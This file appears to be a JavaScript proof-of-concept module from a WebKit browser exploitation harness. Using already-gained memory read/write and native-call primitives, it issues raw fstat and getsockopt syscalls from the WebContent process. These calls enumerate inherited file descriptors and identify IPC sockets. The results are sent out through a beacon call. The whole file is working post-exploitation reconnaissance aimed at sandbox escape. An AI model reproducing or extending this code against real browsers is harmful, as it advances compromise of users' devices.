// probe273 — enumerate the WebContent process's inherited fds.
// The harness opens its own sockets at fd 5+, but the browser hands the
// process fds for the WebKit IPC / GPU / shared memory. For each fd 0..15:
//   fstat(fd, st)      -> ret 0 = open, -1 = closed/EBADF
//   getsockopt(fd, SOL_SOCKET, SO_TYPE) -> 0 = socket, -1 = not a socket
// A socket fd is an IPC channel; a non-socket open fd is a device/file.
const P273_FDS = 16;
const P273_SOL_SOCKET = 0xffff;
const P273_SO_TYPE = 0x1008;

globalThis.POC_ROUNDS = 1;
globalThis.POC_QUIET = false;

let P273_st = 0, P273_out = 0, P273_lenp = 0;

function poc_prepare() {
  P273_st = malloc(0x80);
  P273_out = malloc(0x10);
  P273_lenp = malloc(8);
  for (let i = 0; i < 0x80; i++) write8(P273_st + i, 0);
  for (let i = 0; i < 0x10; i++) write8(P273_out + i, 0);
  write32(P273_lenp, 4); write32(P273_lenp + 4, 0);
  globalThis.PROBE_OUTPUTS = [];
}
function poc_run() {
  const t = native_context.targets;
  const calls = [];
  for (let fd = 0; fd < P273_FDS; fd++) {
    calls.push({ rax: 189, address: t.syscall_wrapper, args: [fd, P273_st], tag: 'st' + fd });
    calls.push({ rax: 118, address: t.syscall_wrapper, args: [fd, P273_SOL_SOCKET, P273_SO_TYPE, P273_out, P273_lenp], tag: 'so' + fd });
  }
  calls.push({ address: t.errno_fn, args: [], tag: 'errno' });
  return calls;
}
function poc_done() { return true; }
function poc_finish() {
  const base = native_context.stage.backing;
  const g = (idx) => stage_view.getUint32(0xc000 + idx * 8, true) | 0;
  let s = '';
  for (let fd = 0; fd < P273_FDS; fd++) {
    const st = g(1 + fd * 2);
    const so = g(2 + fd * 2);
    if (st === 0 || so === 0) s += `|${fd}:st=${st},so=${so}`;
  }
  // also dump the first open fd's stat head to learn the mode offset
  let sthex = '';
  for (let i = 0; i < 0x20; i++) sthex += ('0' + stage_view.getUint8(P273_st - base + i).toString(16)).slice(-2);
  beacon('P273', `${s}|st=${sthex}`);
}
